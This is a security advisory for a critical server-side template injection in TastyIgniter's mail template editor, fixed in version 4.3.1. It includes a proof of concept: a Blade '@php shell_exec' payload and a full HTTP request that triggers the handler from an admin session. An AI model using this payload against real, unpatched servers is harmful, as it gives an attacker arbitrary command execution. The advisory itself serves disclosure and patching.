---
id: "ghsa-743w-g9pf-8p94"
title: "GHSA-743w-g9pf-8p94: TastyIgniter mail template editor allows remote code execution via server-side template injection"
aliases:
  - "GHSA-743w-g9pf-8p94"
  - "CVE-2026-69178"
order: 79738874
ghsa:
  id: "GHSA-743w-g9pf-8p94"
  severity: "CRITICAL"
  published: "2026-11-25T22:24:13Z"
  modified: "2026-11-25T22:24:13Z"
  ecosystems:
    - "Packagist"
  packages:
    - "tastyigniter/tastyigniter"
  cwes:
    - "CWE-1336"
---

# GHSA-743w-g9pf-8p94: TastyIgniter mail template editor allows remote code execution via server-side template injection

| Field | Value |
| --- | --- |
| Advisory | GHSA-743w-g9pf-8p94 |
| Aliases | CVE-2026-69178 |
| GitHub severity | CRITICAL |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:H/UI:N/S:C/C:H/I:H/A:H` |
| Weaknesses | [CWE-1336](https://cwe.mitre.org/data/definitions/1336.html) |
| Published | 2026-11-25T22:24:13Z |
| Modified | 2026-11-25T22:24:13Z |
| Reviewed by GitHub | 2026-11-25T22:24:13Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | tastyigniter/tastyigniter | introduced 0, fixed 4.3.1 |  |

## Details

##### Summary
**Where:** `POST /admin/mail_templates/edit/{id}` → body field  
**Who can trigger:** Any admin user with `Admin.MailTemplates` permission  
**Impact:** Arbitrary PHP execution on the server — full RCE

##### Details
The Mail templates is vulnerable to SSTI and did not perform an validation and sanitization.

##### PoC

- login as admin
- create new mail template with following command

```
@php echo shell_exec('echo "RCE Executed";id'); @endphp
```  

- save the request
- execute the request using `X-IGNITER-REQUEST-HANDLER: onTestTemplate`

Request
```http
POST /admin/mail_templates/edit/20 HTTP/1.1
Host: localhost:8888
Content-Length: 47
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/146.0.0.0 Safari/537.36
sec-ch-ua-platform: "Linux"
X-CSRF-TOKEN: L22Pxu6L5hHmHgoC4RB1Zz5Py16muXvsRIOBtxuY
Accept-Language: en-US,en;q=0.9
sec-ch-ua: "Not-A.Brand";v="24", "Chromium";v="146"
sec-ch-ua-mobile: ?0
X-Requested-With: XMLHttpRequest
X-IGNITER-REQUEST-PARTIALS: 
Accept: */*
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-IGNITER-REQUEST-HANDLER: onTestTemplate
Origin: http://localhost:8888
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: http://localhost:8888/admin/mail_templates/edit/20
Accept-Encoding: gzip, deflate, br
Cookie: laravel_session=eyJpdiI6IkxRY3hrdXkyY01mN3RONXZwNjlDRnc9PSIsInZhbHVlIjoibkZSNHNWWW5hTDZtWXpIbmdnUkM0aFJZZFJRM2V5czVXWUd6TkxwUVFhUUplVGNuY3B5Z1NKZk9TMlc1R1c3akhoakpaUE9MM0ZUcW5tclBtZi80ZXExR3hpUm5hOU40UDl0NWNSWUpNUmNmU043Qmx4aEk4ZWxQQnZUanBPUHoiLCJtYWMiOiI5YmRkMGQ0M2I5M2EzYzRmNGJjOGU5ODhkY2M2MmU1MmI0ODYzYjc5YjQ2OTIzY2Y2NDJiZTRhZDBmOTQyNDUwIiwidGFnIjoiIn0%3D; remember_igniter-admin_d89cc32487145546aea44c0efb53f29c32adfc35=eyJpdiI6IjhvRGwrR1drU2JrTEhqcHh6QlNRdFE9PSIsInZhbHVlIjoiT2dpbUpNMGZkZzZUNVNZTFkyOFJtc25sZ2FXR3NxQ3JLMFBWUk5wNnl2WWtaNlpsNnBDYldFNkpMbEFKeVhnbjZWQW1MZzZPT3NjNlV0V3l5Z1NMVG9jamNFK0dzbFA4LzZhREFSNFFHQVNSTmJYOEFiOG0rZ0s2T1VQVmdCTlNrMVZ2dHBqMXMxazV5QWp2cXRCSjhoaU81aTlDeVBzaC9nbHlJRlM5SlYveDdTL2RUSG56NGZLQWNqOHVUTW5XalhjdWpwN1c3TjF6OGw3WVpNUndrZUY3dmRDQy8zR1J6MzJtaE81L1VxMD0iLCJtYWMiOiJmYzI5Y2E0ZTkyOTUyN2I5YmYzZjQzZWE0MDY2YTk0NTRkOWQ3MTEyODRmZjBjNzU2MGMyZWQwNmEwYWY5MDc1IiwidGFnIjoiIn0%3D; XSRF-TOKEN=eyJpdiI6IlZpTmZQTTREUHhpTE44ZUgxZVZ5Zmc9PSIsInZhbHVlIjoiOTRWSUtCQjM2ZmRwdjA3MVI2aHBjM3dITDViL0t0ajlPd1dTQ0xCZ3IxVGNGQWk2bzlDUEtLeFRZTlBXZDc2V0tuREZWVTVBakJTRjU4d052aEZxeUEvcU1BVFhmMjlPY2RGOHdWY1p4d25saSs0UHovZzFQaU1FeU9vKy9tbEoiLCJtYWMiOiJlZmRhNjZmNWU0MmY2MjZjYzJjNjMyY2JlNTMwNmJjZDMxOTU3MzFkOWQ4MDZiOGVkM2I3ZmY4NTAxOTdhYTU5IiwidGFnIjoiIn0%3D; tastyigniter_session=eyJpdiI6IjRVU3c4T2Y2dnVhREtyZkxQZitPUHc9PSIsInZhbHVlIjoiWFFXaDVNbzJISlJZRjdRTVI3L2FNYUNxdklvVHZpb3FwNFA4M2J0aTBqNFI2VU8vL09lYWhlOVd3K1lhdFR5eEJTWUxxLzRHM0Z5KzlaUkhCOTdVMDEzc25PaWNzOE1yWW9PQkZSWHZZUVJGNnRkNGRuWVhvRC82RVl5YTU1ZnciLCJtYWMiOiI0ZjY2ODIxYWU1N2FkYmUxNGM5OWQ4ODU0MDU2YzRhODY1MmFlNmVkOTgwZTIzN2E0YjE0Y2MwMzg3NTc4MTZhIiwidGFnIjoiIn0%3D
Connection: keep-alive

_token=L22Pxu6L5hHmHgoC4RB1Zz5Py16muXvsRIOBtxuY
```

- For the response, can check in the log.

image

   

##### Impact
If attacker have access to admin user, it is possible to abuse this vulnerability to gain access into the system.

## References

- WEB: <https://github.com/tastyigniter/TastyIgniter/security/advisories/GHSA-743w-g9pf-8p94>
- WEB: <https://github.com/tastyigniter/core/commit/785aa660f77fee9a221857b8b1f11b68a35fd257>
- PACKAGE: <https://github.com/tastyigniter/TastyIgniter>
- WEB: <https://github.com/tastyigniter/core/releases/tag/v4.3.1>
